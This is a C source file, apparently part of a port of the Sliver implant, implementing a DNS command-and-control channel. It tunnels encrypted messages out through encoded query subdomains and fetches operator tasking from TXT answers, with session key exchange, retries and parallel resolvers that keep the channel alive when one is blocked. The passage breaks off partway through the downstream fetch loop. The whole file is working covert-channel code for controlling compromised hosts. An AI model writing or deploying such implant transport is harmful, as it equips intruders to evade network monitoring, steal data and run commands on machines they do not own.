/* src/transport/channel_dns.c - DNS C2 channel (POLL) over UDP/TXT.
 *
 * Wire facts (verified against implant/sliver/transports/dnsclient and
 * server/c2/dns.go; see docs/refactor/26-dns-wg-transport-plan.md):
 *
 *   query   : <base32(dnspb.DNSMessage) split into <=63 char labels>.<parent>
 *   answer  : TXT record whose character-strings concatenate to base64(payload),
 *             base64 being Sliver's custom alphabet (SLIVER_ENCODER_BASE64).
 *             A-record answers only carry the CRC32 ack of the query, so the
 *             client ignores them beyond "the server accepted the message".
 *
 * Message flow:
 *   INIT            TXT  [32B peer pubkey digest][age key exchange]  (chunked;
 *                        only the last chunk's answer is meaningful)
 *   DATA_FROM_IMPLANT A  ciphertext chunks of one envelope
 *   POLL            TXT  -> DNSMessage{MANIFEST, ID, Size}
 *   DATA_TO_IMPLANT TXT  -> DNSMessage{Data} for [Start,Stop)
 *   CLEAR           A    release the outgoing message
 *
 * The session id is the low 24 bits of the message id (msgCount<<24 | sessionID),
 * matching msgID()/nextMsgID() on the Go side. Envelope encryption is the same
 * CipherContext as HTTP C2: upstream is bare nonce||AEAD, downstream is
 * [74B minisign signature][nonce||AEAD] and must verify before use.
 *
 * Resolvers: the Go implant discovers the system resolver; this port needs the
 * resolver handed to it explicitly for now - `dns://<parent>?resolvers=<ip>[:port]`
 * (comma or space separated). Without it the dial fails with a clear reason
 * instead of guessing.
 */
#include "sliver/channel.h"
#include "sliver/refcount.h"

#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#include "sliver/config.h"
#include "sliver/crypto.h"
#include "sliver/dns_proto.h"
#include "sliver/log.h"
#include "sliver/platform.h"
#include "sliver/transport.h"

#define DNS_MAX_QNAME 512
#define DNS_MAX_PACKET 1500
#define DNS_MAX_CHUNKS 4096
#define DNS_TXT_CHUNK_BYTES 182 /* the Go client's bytesPerTxt */
#define DNS_DEFAULT_TIMEOUT_MS 3000
#define DNS_RETRIES 2
/* Several resolvers are queried in parallel and the first usable answer wins: a
 * censored or dead resolver must not stall the channel. */
#define DNS_MAX_RESOLVERS 4
#define DNS_DRAIN_ROUNDS 3
#define DNS_PROTO_MAX_RESPONSE (4u * 1024u * 1024u)

typedef struct {
  char parent[256]; /* normalised to ".example.com." like the Go client */
  char resolver_host[DNS_MAX_RESOLVERS][128];
  uint16_t resolver_port[DNS_MAX_RESOLVERS];
  int resolver_count;
  int timeout_ms;
  uint32_t session_id; /* low 24 bits of every message id */
  uint32_t msg_count;
  unsigned char key[SLIVER_CHACHAPOLY_KEY_LEN];
  sliver_socket_t *socks[DNS_MAX_RESOLVERS];
  size_t subdata_space;
  uint16_t txid;
  int established;
  /* In-flight sends from worker threads (async exec, shell reader). */
  sliver_refcount_t refcount;
  /* send and recv share the txid counter and the UDP sockets, so they must never run
   * concurrently: a worker POST used to eat the loop's answer and drop the frame. */
  sliver_mutex_t *io_lock;
} dns_chan_t;

/* --- DNS packet plumbing ------------------------------------------------- */
/* Declared before use: GCC 14 makes an implicit function declaration an error, GCC 13 only warns,
 * which is how this survived - the file is not compiled by any default build here. */
static int dns_recv_inner(dns_chan_t *d, sliver_buf_t *env_out);
static int dns_send_inner(sliver_channel_t *c, const void *envelope, size_t len);

static int dns_put_u16(unsigned char *p, uint16_t v) {
  p[0] = (unsigned char)(v >> 8);
  p[1] = (unsigned char)(v & 0xff);
  return 2;
}

static uint16_t dns_get_u16(const unsigned char *p) {
  return (uint16_t)(((uint16_t)p[0] << 8) | p[1]);
}


/* Builds a single-question query. qname is dotted and NUL terminated. */
static int dns_build_query(unsigned char *out, size_t cap, size_t *out_len, uint16_t txid,
                           const char *qname, uint16_t qtype) {
  size_t used = 12;
  const char *label = qname;

  if (out == NULL || qname == NULL || cap < 16) {
    return -1;
  }
  memset(out, 0, 12);
  used = 0;
  used += (size_t)dns_put_u16(out + used, txid);
  used += (size_t)dns_put_u16(out + used, 0x0100); /* RD */
  used += (size_t)dns_put_u16(out + used, 1);      /* QDCOUNT */
  used += (size_t)dns_put_u16(out + used, 0);      /* ANCOUNT */
  used += (size_t)dns_put_u16(out + used, 0);      /* NSCOUNT */
  used += (size_t)dns_put_u16(out + used, 0);      /* ARCOUNT */

  while (*label != '\0') {
    const char *dot = strchr(label, '.');
    size_t len = dot != NULL ? (size_t)(dot - label) : strlen(label);
    if (len == 0) {
      label = dot != NULL ? dot + 1 : label + len;
      continue;
    }
    if (len > 63 || used + 1 + len + 5 > cap) {
      return -1;
    }
    out[used++] = (unsigned char)len;
    memcpy(out + used, label, len);
    used += len;
    if (dot == NULL) {
      break;
    }
    label = dot + 1;
  }
  if (used + 5 > cap) {
    return -1;
  }
  out[used++] = 0; /* root */
  used += (size_t)dns_put_u16(out + used, qtype);
  used += (size_t)dns_put_u16(out + used, 1); /* IN */
  *out_len = used;
  return 0;
}

/* Skips a (possibly compressed) name. */
static int dns_skip_name(const unsigned char *pkt, size_t len, size_t *pos) {
  size_t p = *pos;
  for (;;) {
    unsigned char c;
    if (p >= len) {
      return -1;
    }
    c = pkt[p];
    if (c == 0) {
      p++;
      break;
    }
    if ((c & 0xc0) == 0xc0) {
      if (p + 1 >= len) {
        return -1;
      }
      p += 2;
      break;
    }
    p += 1 + (size_t)c;
  }
  *pos = p;
  return 0;
}

/* Extracts the TXT payload (all character-strings concatenated) or the 4 byte A
 * payload. Returns 0 with *out_len set, -1 when the packet has no such answer. */
static int dns_parse_answers(const unsigned char *pkt, size_t len, uint16_t want_type,
                             unsigned char *out, size_t cap, size_t *out_len) {
  size_t pos = 12;
  uint16_t qdcount;
  uint16_t ancount;
  int found = 0;

  if (len < 12 || out == NULL || out_len == NULL) {
    return -1;
  }
  *out_len = 0;
  qdcount = dns_get_u16(pkt + 4);
  ancount = dns_get_u16(pkt + 6);
  for (uint16_t i = 0; i < qdcount; ++i) {
    if (dns_skip_name(pkt, len, &pos) != 0 || pos + 4 > len) {
      return -1;
    }
    pos += 4;
  }
  for (uint16_t i = 0; i < ancount; ++i) {
    uint16_t type;
    uint16_t rdlength;
    size_t rdata;
    if (dns_skip_name(pkt, len, &pos) != 0 || pos + 10 > len) {
      return -1;
    }
    type = dns_get_u16(pkt + pos);
    rdlength = dns_get_u16(pkt + pos + 8);
    rdata = pos + 10;
    if (rdata + rdlength > len) {
      return -1;
    }
    pos = rdata + rdlength;
    if (type != want_type || found) {
      continue;
    }
    if (type == 16) {
      /* TXT: a sequence of length-prefixed strings. */
      size_t p = rdata;
      size_t used = 0;
      while (p < rdata + rdlength) {
        size_t n = pkt[p++];
        if (p + n > rdata + rdlength || used + n > cap) {
          return -1;
        }
        memcpy(out + used, pkt + p, n);
        used += n;
        p += n;
      }
      *out_len = used;
      found = 1;
    } else if (type == 1) {
      if (rdlength != 4 || cap < 4) {
        return -1;
      }
      memcpy(out, pkt + rdata, 4);
      *out_len = 4;
      found = 1;
    }
  }
  return found ? 0 : -1;
}

/* --- message exchange ---------------------------------------------------- */
/* Sends `query` to every resolver. Returns the number of sockets that accepted it. */
static int dns_send_all(dns_chan_t *d, const unsigned char *query, size_t query_len) {
  int sent = 0;
  int i;
  for (i = 0; i < d->resolver_count; ++i) {
    if (sliver_socket_send(d->socks[i], query, query_len) >= 0) {
      sent++;
    }
  }
  return sent;
}

/* Waits for an answer to `txid` on any resolver; returns its index or -1.
 * rcode errors from one resolver do not end the wait: another may still answer. */
static int dns_wait_answer(dns_chan_t *d, unsigned char *packet, size_t packet_cap,
                           uint16_t txid, const char *qname, uint16_t qtype, long *len_out) {
  int round;
  int i;
  for (round = 0; round < DNS_DRAIN_ROUNDS; ++round) {
    for (i = 0; i < d->resolver_count; ++i) {
      long n = sliver_socket_recv(d->socks[i], packet, packet_cap);
      if (n <= 0) {
        continue; /* this socket has nothing yet */
      }
      if (dns_get_u16(packet) != txid) {
        continue; /* stale datagram from an earlier query */
      }
      if ((packet[3] & 0x0f) != 0) {
        unsigned rcode = (unsigned)(packet[3] & 0x0f);
        if (rcode == 3) {
          /* NXDOMAIN is almost always a zone mismatch, not a network problem: the
           * listener answered, it just does not own the parent domain. Name the
           * query and the fix so the operator does not have to guess. */
          char zone[256];
          size_t zlen = strlen(d->parent);
          /* d->parent is stored DNS-style (".acc.test."): strip the outer dots so the
           * hint can be pasted into the console verbatim. */
          (void)snprintf(zone, sizeof(zone), "%s", d->parent);
          if (zlen > 2 && zone[zlen - 1] == '.') {
            zone[zlen - 1] = '\0';
          }
          LOG_WARN("dns: NXDOMAIN (type %u) from %s:%u for parent %s - the listener is not "
                   "authoritative for it; start it with: dns --domains %s",
                   (unsigned)qtype, d->resolver_host[i], (unsigned)d->resolver_port[i], zone + 1,
                   zone + 1);
        } else {
          LOG_WARN("dns: rcode %u for %s (type %u) from %s:%u", rcode, qname, (unsigned)qtype,
                   d->resolver_host[i], (unsigned)d->resolver_port[i]);
        }
        continue;
      }
      *len_out = n;
      return i;
    }
  }
  return -1;
}

/* Decodes the payload carried by an answer: TXT answers are base64 wrapped, A
 * answers carry the checksum only. */
static int dns_decode_payload(const unsigned char *packet, size_t packet_len, uint16_t qtype,
                              unsigned char *out, size_t cap, size_t *out_len) {
  if (out_len != NULL) {
    *out_len = 0;
  }
  if (qtype == 16) {
    unsigned char b64[DNS_MAX_PACKET];
    size_t b64_len = 0;
    unsigned char *decoded = NULL;
    size_t decoded_len = 0;
    if (dns_parse_answers(packet, packet_len, 16, b64, sizeof(b64), &b64_len) != 0) {
      return -1;
    }
    if (sliver_encoder_decode(SLIVER_ENCODER_BASE64, b64, b64_len, &decoded, &decoded_len) != 0) {
      LOG_WARN("dns: TXT payload is not valid base64 (%u chars)", (unsigned)b64_len);
      return -1;
    }
    if (decoded_len > cap) {
      free(decoded);
      return -1;
    }
    if (out != NULL) {
      memcpy(out, decoded, decoded_len);
    }
    if (out_len != NULL) {
      *out_len = decoded_len;
    }
    free(decoded);
    return 0;
  }
  /* A answers: the checksum is informational (the Go client ignores it too). */
  return dns_parse_answers(packet, packet_len, 1, out, cap, out_len);
}

static int dns_ask(dns_chan_t *d, const char *qname, uint16_t qtype, int want_payload,
                   unsigned char *out, size_t cap, size_t *out_len) {
  unsigned char query[DNS_MAX_QNAME];
  unsigned char packet[DNS_MAX_PACKET];
  size_t query_len = 0;
  int attempt;

  if (out_len != NULL) {
    *out_len = 0;
  }
  d->txid = (uint16_t)(d->txid + 1);
  if (dns_build_query(query, sizeof(query), &query_len, d->txid, qname, qtype) != 0) {
    LOG_WARN("dns: query name too long (%u chars)", (unsigned)strlen(qname));
    return -1;
  }
  for (attempt = 0; attempt <= DNS_RETRIES; ++attempt) {
    long n = 0;
    int answered;

    if (dns_send_all(d, query, query_len) == 0) {
      LOG_WARN("dns: send failed on all %d resolvers", d->resolver_count);
      return -1;
    }
    answered = dns_wait_answer(d, packet, sizeof(packet), d->txid, qname, qtype, &n);
    if (answered < 0) {
      continue; /* every resolver timed out: retry the whole round */
    }
    if (d->resolver_count > 1) {
      LOG_DEBUG("dns: answered by resolver %s:%u", d->resolver_host[answered],
                (unsigned)d->resolver_port[answered]);
    }
    if (!want_payload) {
      /* The server acknowledged the message; intermediate INIT chunks and uploads
       * carry no payload in the answer. */
      return 0;
    }
    return dns_decode_payload(packet, (size_t)n, qtype, out, cap, out_len);
  }
  return -1;
}
/* Splits `data` into subdomains so every encoded label set fits subdata_space. */
/* Sends one chunk without waiting for its ack. The server reassembles by the
 * start/stop/size fields, so chunk order does not matter; waiting for an ack per
 * chunk turned a 291 KB reply into ~1900 round trips and blew the server's RPC
 * deadline (the operator saw "implant timeout" while the command had long
 * finished). */
static int dns_send_chunk(dns_chan_t *d, const char *qname, uint16_t qtype) {
  unsigned char query[DNS_MAX_QNAME];
  size_t query_len = 0;

  d->txid = (uint16_t)(d->txid + 1);
  if (dns_build_query(query, sizeof(query), &query_len, d->txid, qname, qtype) != 0) {
    return -1;
  }
  if (dns_send_all(d, query, query_len) == 0) {
    return -1;
  }
  return 0;
}

/* Drains pending acks so the final wait sees the reply instead of a backlog of
 * stale CRC32 answers (the wait loop only looks at a few rounds). */
static void dns_drain_acks(dns_chan_t *d) {
  unsigned char scratch[DNS_MAX_PACKET];
  int i;

  for (i = 0; i < d->resolver_count; ++i) {
    int guard = 0;
    sliver_socket_set_recv_timeout(d->socks[i], 30);
    while (guard++ < 2048) {
      if (sliver_socket_recv(d->socks[i], scratch, sizeof(scratch)) <= 0) {
        break;
      }
    }
    sliver_socket_set_recv_timeout(d->socks[i], d->timeout_ms / DNS_DRAIN_ROUNDS > 200
                                                    ? d->timeout_ms / DNS_DRAIN_ROUNDS
                                                    : 200);
  }
}
/* v0.21: encode one [start, stop) block and fire it at the server without waiting.
 *
 * Used to resend the ranges the server reported as missing. Those ranges always come from
 * chunks that fitted before, so no shrinking loop is needed here; if the name does not fit
 * we report failure and the caller falls back to resending the whole envelope.
 */
static int dns_resend_range(dns_chan_t *d, uint32_t type, uint32_t id, const unsigned char *data,
                            size_t data_len, size_t start, size_t stop) {
  sliver_dns_msg_t msg;
  sliver_buf_t raw;
  unsigned char *enc = NULL;
  size_t enc_len = 0;
  char qname[DNS_MAX_QNAME];
  size_t used = 0;
  size_t i;

  if (data == NULL || stop > data_len || stop <= start) {
    return -1;
  }
  memset(&msg, 0, sizeof(msg));
  msg.type = type;
  msg.id = id;
  msg.start = (uint32_t)start;
  msg.stop = (uint32_t)stop;
  msg.size = (uint32_t)data_len;
  msg.data = data + start;
  msg.data_len = stop - start;

  sliver_buf_init(&raw);
  if (sliver_dns_msg_encode(&raw, &msg) != 0 ||
      sliver_encoder_encode(SLIVER_ENCODER_BASE32, raw.data, raw.len, &enc, &enc_len) != 0) {
    sliver_buf_free(&raw);
    free(enc);
    return -1;
  }
  sliver_buf_free(&raw);

  qname[0] = '\0';
  for (i = 0; i < enc_len; i += 63) {
    size_t take = enc_len - i < 63 ? enc_len - i : 63;
    if (used + take + 2 >= sizeof(qname)) {
      free(enc);
      return -1;
    }
    if (i != 0) {
      qname[used++] = '.';
    }
    memcpy(qname + used, enc + i, take);
    used += take;
  }
  qname[used] = '\0';
  free(enc);
  if (used + strlen(d->parent) + 1 >= sizeof(qname)) {
    return -1;
  }
  (void)snprintf(qname + used, sizeof(qname) - used, "%s", d->parent);
  return dns_send_chunk(d, qname, 16); /* payload queries are TXT */
}

static int dns_one_message(dns_chan_t *d, uint32_t type, uint32_t id, const unsigned char *data,
                           size_t data_len, uint16_t qtype, int want_payload,
                           unsigned char *last_resp, size_t last_cap, size_t *last_len) {
  size_t start = 0;
  unsigned chunks = 0;
  if (last_len != NULL) {
    *last_len = 0;
  }
  if (data_len == 0) {
    sliver_dns_msg_t msg = {type, id, 0, 0, 0, NULL, 0};
    sliver_buf_t raw;
    unsigned char *enc = NULL;
    size_t enc_len = 0;
    char qname[DNS_MAX_QNAME];
    size_t used;
    sliver_buf_init(&raw);
    if (sliver_dns_msg_encode(&raw, &msg) != 0 ||
        sliver_encoder_encode(SLIVER_ENCODER_BASE32, raw.data, raw.len, &enc, &enc_len) != 0) {
      sliver_buf_free(&raw);
      return -1;
    }
    sliver_buf_free(&raw);
    used = (size_t)snprintf(qname, sizeof(qname), "%.*s%s", (int)(enc_len > 63 ? 63 : enc_len),
                            (const char *)enc, d->parent);
    free(enc);
    if (used >= sizeof(qname)) {
      return -1;
    }
    return dns_ask(d, qname, qtype, want_payload, last_resp, last_cap, last_len);
  }

  while (start < data_len) {
    size_t stop = start + (d->subdata_space * 5) / 8;
    unsigned char *enc = NULL;
    size_t enc_len = 0;
    sliver_dns_msg_t msg;
    sliver_buf_t raw;
    char qname[DNS_MAX_QNAME];
    size_t i;
    int ok = 0;

    if (stop > data_len) {
      stop = data_len;
    }
    if (stop <= start) {
      stop = start + 1;
    }
    /* Shrink until the base32 form fits the space the parent domain leaves. */
    for (;;) {
      msg.type = type;
      msg.id = id;
      msg.start = (uint32_t)start;
      msg.stop = (uint32_t)stop;
      msg.size = (uint32_t)data_len;
      msg.data = data + start;
      msg.data_len = stop - start;
      sliver_buf_init(&raw);
      enc = NULL;
      enc_len = 0;
      if (sliver_dns_msg_encode(&raw, &msg) != 0 ||
          sliver_encoder_encode(SLIVER_ENCODER_BASE32, raw.data, raw.len, &enc, &enc_len) != 0) {
        sliver_buf_free(&raw);
        free(enc);
        return -1;
      }
      sliver_buf_free(&raw);
      if (enc_len <= d->subdata_space || stop == start + 1) {
        ok = 1;
        break;
      }
      free(enc);
      enc = NULL;
      stop--;
    }
    if (!ok) {
      free(enc);
      return -1;
    }
    /* 63 char labels, joined with '.', then the parent (which starts with '.'). */
    qname[0] = '\0';
    {
      size_t used = 0;
      for (i = 0; i < enc_len; i += 63) {
        size_t take = enc_len - i < 63 ? enc_len - i : 63;
        if (used + take + 2 >= sizeof(qname)) {
          free(enc);
          return -1;
        }
        if (i != 0) {
          qname[used++] = '.';
        }
        memcpy(qname + used, enc + i, take);
        used += take;
      }
      qname[used] = '\0';
      if (used + strlen(d->parent) + 1 >= sizeof(qname)) {
        free(enc);
        return -1;
      }
      (void)snprintf(qname + used, sizeof(qname) - used, "%s", d->parent);
    }
    free(enc);
    chunks++;
    if (stop >= data_len) {
      /* Last chunk: the only one that needs the server's answer.
       *
       * v0.21: for upstream payloads it is asked over TXT so the answer can carry the
       * ranges the server never received (A-record answers only have room for a checksum).
       * An empty or unparseable TXT answer means "an older server" and is treated as a
       * plain acknowledgement - otherwise pairing a new implant with an old server would
       * degrade into a whole-envelope resend. */
      int attempt;
      int acked = 0;
      uint16_t final_qtype = qtype;
      int final_payload = want_payload;
      unsigned char txt_resp[DNS_MAX_PACKET];
      size_t txt_len = 0;
      int have_txt_answer = 0;
      int missing_round;

      dns_drain_acks(d);
      if (type == SLIVER_DNS_DATA_FROM_IMPLANT && data_len > 0) {
        /* Preferred path: TXT, so the answer can carry the ranges the server never got. */
        if (dns_ask(d, qname, 16, 1, txt_resp, sizeof(txt_resp), &txt_len) == 0) {
          acked = 1;
          have_txt_answer = 1;
        } else {
          /* An older listener answers TXT with no records at all. Fall back to the A
           * query it does answer, which is exactly what this code did before v0.21 - the
           * compatibility matrix in docs/refactor/46 depends on this. */
          LOG_DEBUG("dns: no TXT answer for the final chunk, falling back to A");
          txt_len = 0;
        }
      }
      for (attempt = 1; !acked && attempt <= 2; ++attempt) {
        if (dns_ask(d, qname, final_qtype, final_payload, last_resp, last_cap, last_len) == 0) {
          acked = 1;
          break;
        }
        /* Only the final block needs an acknowledgement; every other block was
         * fire-and-forget and the server tolerates duplicates (it reassembles by
         * start/stop/size). So re-ask just this block before falling back to a
         * whole-message resend: one lost block used to cost 300+ queries. */
        LOG_WARN("dns: final chunk not acknowledged (attempt %d/2), re-asking it",
                 attempt);
      }
      if (!acked) {
        return -1;
      }
      (void)final_qtype;
      (void)final_payload;
      for (missing_round = 1; missing_round <= 2; ++missing_round) {
        sliver_dns_msg_t answer;
        size_t r;

        if (txt_len == 0) {
          break; /* no TXT answer: an older server, already acknowledged */
        }
        if (sliver_dns_msg_decode(txt_resp, txt_len, &answer) != 0) {
          break; /* unparseable answer: treat as acknowledged */
        }
        if (answer.missing_count == 0) {
          break;
        }
        LOG_WARN("dns: server reports %u missing range(s) (round %d/2), re-sending them",
                 (unsigned)answer.missing_count, missing_round);
        for (r = 0; r < answer.missing_count; ++r) {
          if (dns_resend_range(d, type, id, data, data_len, answer.missing[r].start,
                               answer.missing[r].stop) != 0) {
            LOG_WARN("dns: could not re-send range [%u,%u)", (unsigned)answer.missing[r].start,
                     (unsigned)answer.missing[r].stop);
          }
        }
        /* Ask the last chunk again so the server re-evaluates coverage. */
        txt_len = 0;
        if (dns_ask(d, qname, 16, 1, txt_resp, sizeof(txt_resp), &txt_len) != 0) {
          LOG_WARN("dns: could not re-ask the final chunk after a partial resend");
          break;
        }
      }
      LOG_DEBUG("dns: message type %u sent in %u chunk(s)", (unsigned)type, (unsigned)chunks);
    } else if (dns_send_chunk(d, qname, qtype) != 0) {
      /* Block-level resend (v0.20): the server reassembles by start/stop/size and keys
       * chunks by Start, so re-sending one block is idempotent. Re-sending only this block
       * keeps the cost at one extra query instead of the whole message (~300 queries for a
       * 48 KiB payload). */
      LOG_WARN("dns: block start=%u could not be sent, re-sending it once", (unsigned)start);
      if (dns_send_chunk(d, qname, qtype) != 0) {
        LOG_WARN("dns: block start=%u still failing, giving up on this message", (unsigned)start);
        return -1;
      }
    }
    start = stop;
  }
  return 0;
}

/* --- session layer ------------------------------------------------------- */
static int dns_establish(dns_chan_t *d) {
  unsigned char key[SLIVER_CHACHAPOLY_KEY_LEN];
  unsigned char *wrapped = NULL;
  size_t wrapped_len = 0;
  unsigned char resp[DNS_MAX_PACKET];
  size_t resp_len = 0;
  unsigned char *plain = NULL;
  size_t plain_len = 0;
  const char *pubkey;
  uint32_t id;
  int rc = -1;

  if (sliver_random_bytes(key, sizeof(key)) != 0) {
    return -1;
  }
  if (sliver_age_keyex_to_server_config(key, sizeof(key), &wrapped, &wrapped_len) != 0) {
    LOG_WARN("dns: age key exchange failed (are the age secrets injected?)");
    return -1;
  }
  id = (d->msg_count++ << 24) | d->session_id;
  if (dns_one_message(d, SLIVER_DNS_INIT, id, wrapped, wrapped_len, 16, 1, resp, sizeof(resp),
                      &resp_len) != 0) {
    LOG_WARN("dns: session init query failed");
    goto done;
  }
  if (resp_len < SLIVER_MINISIGN_RAW_SIG_LEN + SLIVER_CHACHAPOLY_NONCE_LEN +
                     SLIVER_CHACHAPOLY_TAG_LEN) {
    LOG_WARN("dns: session init reply too short (%u bytes)", (unsigned)resp_len);
    goto done;
  }
  pubkey = sliver_config_secret(SLIVER_SECRET_MINISIGN_SERVER_PUBLIC_KEY);
  if (pubkey == NULL || pubkey[0] == '\0' ||
      sliver_minisign_raw_verify(pubkey, resp, resp + SLIVER_MINISIGN_RAW_SIG_LEN,
                                 resp_len - SLIVER_MINISIGN_RAW_SIG_LEN) != 0) {
    LOG_WARN("dns: session init reply signature invalid");
    goto done;
  }
  if (sliver_cipher_decrypt(key, resp + SLIVER_MINISIGN_RAW_SIG_LEN,
                            resp_len - SLIVER_MINISIGN_RAW_SIG_LEN, &plain, &plain_len) != 0 ||
      plain_len < 4) {
    LOG_WARN("dns: session init reply failed to decrypt");
    goto done;
  }
  {
    uint32_t sid = (uint32_t)plain[0];
    sid |= (uint32_t)plain[1] << 8;
    sid |= (uint32_t)plain[2] << 16;
    sid |= (uint32_t)plain[3] << 24;
    if ((sid & 0x00ffffffu) != d->session_id) {
      LOG_WARN("dns: session init reply carried a different session id");
      goto done;
    }
  }
  memcpy(d->key, key, sizeof(key));
  d->established = 1;
  rc = 0;
done:
  free(wrapped);
  free(plain);
  return rc;
}

static int dns_send_envelope(dns_chan_t *d, const void *envelope, size_t len) {
  unsigned char *cipher = NULL;
  size_t cipher_len = 0;
  uint32_t id;
  int rc;

  if (d->io_lock == NULL) {
    d->io_lock = sliver_mutex_create();
  }
  if (d->io_lock != NULL) {
    sliver_mutex_lock(d->io_lock);
  }
  if (!d->established) {
    if (d->io_lock != NULL) {
      sliver_mutex_unlock(d->io_lock);
    }
    return -1;
  }
  if (sliver_cipher_encrypt(d->key, envelope, len, &cipher, &cipher_len) != 0) {
    return -1;
  }
  id = (d->msg_count++ << 24) | d->session_id;
  rc = dns_one_message(d, SLIVER_DNS_DATA_FROM_IMPLANT, id, cipher, cipher_len, 1, 0, NULL, 0, NULL);
  if (rc != 0) {
    /* Chunks are fire-and-forget, so one lost fragment leaves the server with an
     * incomplete message and the operator sees a silent loss. Resending the whole
     * message is safe (the server reassembles by start/stop/size, duplicates just
     * overwrite) and costs one extra round trip only on failure. */
    LOG_WARN("dns: message %u failed, resending the whole envelope once", (unsigned)id);
    rc = dns_one_message(d, SLIVER_DNS_DATA_FROM_IMPLANT, id, cipher, cipher_len, 1, 0, NULL,
                         0, NULL);
  }
  free(cipher);
  if (d->io_lock != NULL) {
    sliver_mutex_unlock(d->io_lock);
  }
  return rc;
}

/* Same lock as the send path: recv owns the txid counter and the sockets while it
 * polls, so a worker send must not interleave with it. */
static int dns_recv_envelope(dns_chan_t *d, sliver_buf_t *env_out) {
  int rc;

  if (d->io_lock == NULL) {
    d->io_lock = sliver_mutex_create();
  }
  if (d->io_lock != NULL) {
    sliver_mutex_lock(d->io_lock);
  }
  rc = dns_recv_inner(d, env_out);
  if (d->io_lock != NULL) {
    sliver_mutex_unlock(d->io_lock);
  }
  return rc;
}

static int dns_recv_inner(dns_chan_t *d, sliver_buf_t *env_out) {
  unsigned char nonce[8];
  unsigned char resp[DNS_MAX_PACKET];
  size_t resp_len = 0;
  sliver_dns_msg_t poll;
  sliver_buf_t raw;
  unsigned char *enc = NULL;
  size_t enc_len = 0;
  char qname[DNS_MAX_QNAME];
  sliver_dns_msg_t manifest;

  sliver_buf_init(env_out);
  if (!d->established) {
    return -1;
  }
  if (sliver_random_bytes(nonce, sizeof(nonce)) != 0) {
    return -1;
  }
  /* POLL: one message, sent as a single TXT query. */
  sliver_buf_init(&raw);
  poll.type = SLIVER_DNS_POLL;
  poll.id = d->session_id;
  poll.start = 0;
  poll.stop = 0;
  poll.size = 0;
  poll.data = nonce;
  poll.data_len = sizeof(nonce);
  if (sliver_dns_msg_encode(&raw, &poll) != 0 ||
      sliver_encoder_encode(SLIVER_ENCODER_BASE32, raw.data, raw.len, &enc, &enc_len) != 0) {
    sliver_buf_free(&raw);
    return -1;
  }
  sliver_buf_free(&raw);
  if (enc_len + strlen(d->parent) + 2 > sizeof(qname) || enc_len > 63) {
    free(enc);
    LOG_WARN("dns: poll message too long");
    return -1;
  }
  (void)snprintf(qname, sizeof(qname), "%.*s%s", (int)enc_len, (const char *)enc, d->parent);
  free(enc);
  if (dns_ask(d, qname, 16, 1, resp, sizeof(resp), &resp_len) != 0) {
    return -1;
  }
  if (sliver_dns_msg_decode(resp, resp_len, &manifest) != 0) {
    LOG_WARN("dns: poll reply is not a DNSMessage");
    return -1;
  }
  if (manifest.type != SLIVER_DNS_MANIFEST) {
    LOG_WARN("dns: unexpected poll reply type %u", (unsigned)manifest.type);
    return -1;
  }
  if (manifest.size == 0) {
    return 1; /* idle */
  }
  if (manifest.size > DNS_PROTO_MAX_RESPONSE) {
    LOG_WARN("dns: manifest too large (%u bytes)", (unsigned)manifest.size);
    return -1;
  }
  {
    unsigned char *blob = (unsigned char *)malloc(manifest.size);
    size_t got = 0;
    size_t start;
    /* Observability (v0.20): how much this payload cost in queries and retries. */
    unsigned block_retries = 0;
    uint64_t fetch_started = sliver_now_ms();
    if (blob == NULL) {
      return -1;
    }
    LOG_INFO("dns: fetching %u block(s) of %u bytes (msg id %u)",
             (unsigned)((manifest.size + DNS_TXT_CHUNK_BYTES - 1) / DNS_TXT_CHUNK_BYTES),
             (unsigned)manifest.size, (unsigned)manifest.id);
    /* Total budget for the whole downstream payload: chunks are fetched one query at a
     * time, so a 4 MiB message used to hold the session for ~23k round trips. On expiry
     * the message is dropped (the session stays alive; the caller polls again). */
    {
      uint64_t fetch_deadline = sliver_now_ms() + 30000;
      for (start = 0; start < manifest.size; start += DNS_TXT_CHUNK_BYTES) {
        if (sliver_now_ms() >= fetch_deadline) {
          LOG_WARN("dns: payload fetch exceeded 30 s at %u/%u bytes, dropping the message",
                   (unsigned)start, (unsigned)manifest.size);
          free(blob);
          return 1; /* idle: the session is fine, this message is lost */
        }
      size_t stop = start + DNS_TXT_CHUNK_BYTES;
      sliver_dns_msg_t req;
      sliver_buf_t raw2;
      unsigned char *enc2 = NULL;
      size_t enc2_len = 0;
      char qname2[DNS_MAX_QNAME];
      size_t chunk_len = 0;
      sliver_dns_msg_t chunk;
      unsigned char chunk_resp[DNS_MAX_PACKET];
      size_t chunk_resp_len = 0;

      if (stop > manifest.size) {
        stop = manifest.size;
      }
      req.type = SLIVER_DNS_DATA_TO_IMPLANT;
      req.id = manifest.id;
      req.start = (uint32_t)start;
      req.stop = (uint32_t)stop;
      req.size = 0;
      req.data = NULL;
      req.data_len = 0;
      sliver_buf_init(&raw2);
      if (sliver_dns_msg_encode(&raw2, &req) != 0 ||
          sliver_encoder_encode(SLIVER_ENCODER_BASE32, raw2.data, raw2.len, &enc2, &enc2_len) != 0) {
        sliver_buf_free(&raw2);
        free(blob);
        return -1;
      }
      {
        sliver_dns_msg_t echo;
        if (sliver_dns_msg_decode(raw2.data, raw2.len, &echo) == 0) {
          LOG_DEBUG("dns: encoded block req type=%u start=%u stop=%u size=%u len=%u",
                    (unsigned)echo.type, (unsigned)echo.start, (unsigned)echo.stop,
                    (unsigned)echo.size, (unsigned)raw2.len);
        }
      }
      sliver_buf_free(&raw2);
      if (enc2_len + strlen(d->parent) + 2 > sizeof(qname2) || enc2_len > 63) {
        free(enc2);
        free(blob);
        return -1;
      }
      (void)snprintf(qname2, sizeof(qname2), "%.*s%s", (int)enc2_len, (const char *)enc2,
                     d->parent);
      free(enc2);
      {
        /* Per-block retry (v0.19): one lost query used to cost the whole message. The
         * server serves any [start, stop) range (DNSSession.OutgoingRead) and its
         * reassembly is idempotent (PendingEnvelope.Insert keys by Start), so re-asking a
         * single block is both safe and cheap - it turns "message lost" into "one more
         * query". The 30 s budget above still bounds the whole payload. */
        int attempt;
        int got_chunk = 0;

        for (attempt = 1; attempt <= 3; ++attempt) {
          chunk_resp_len = 0;
          LOG_DEBUG("dns: asking block start=%u stop=%u (attempt %d/3)", (unsigned)start,
                    (unsigned)stop, attempt);
          /* The server's DATA_TO_IMPLANT answer carries only Start and Data
           * (server/c2/dns.go builds DNSMessage{Start: msg.Start, Data: data}): do NOT
           * require ID/Stop to be echoed - the stub used to echo them, which hid this.
           * What must hold is that the payload is exactly the range we asked for, and that
           * any field the peer *did* fill in agrees with the request. */
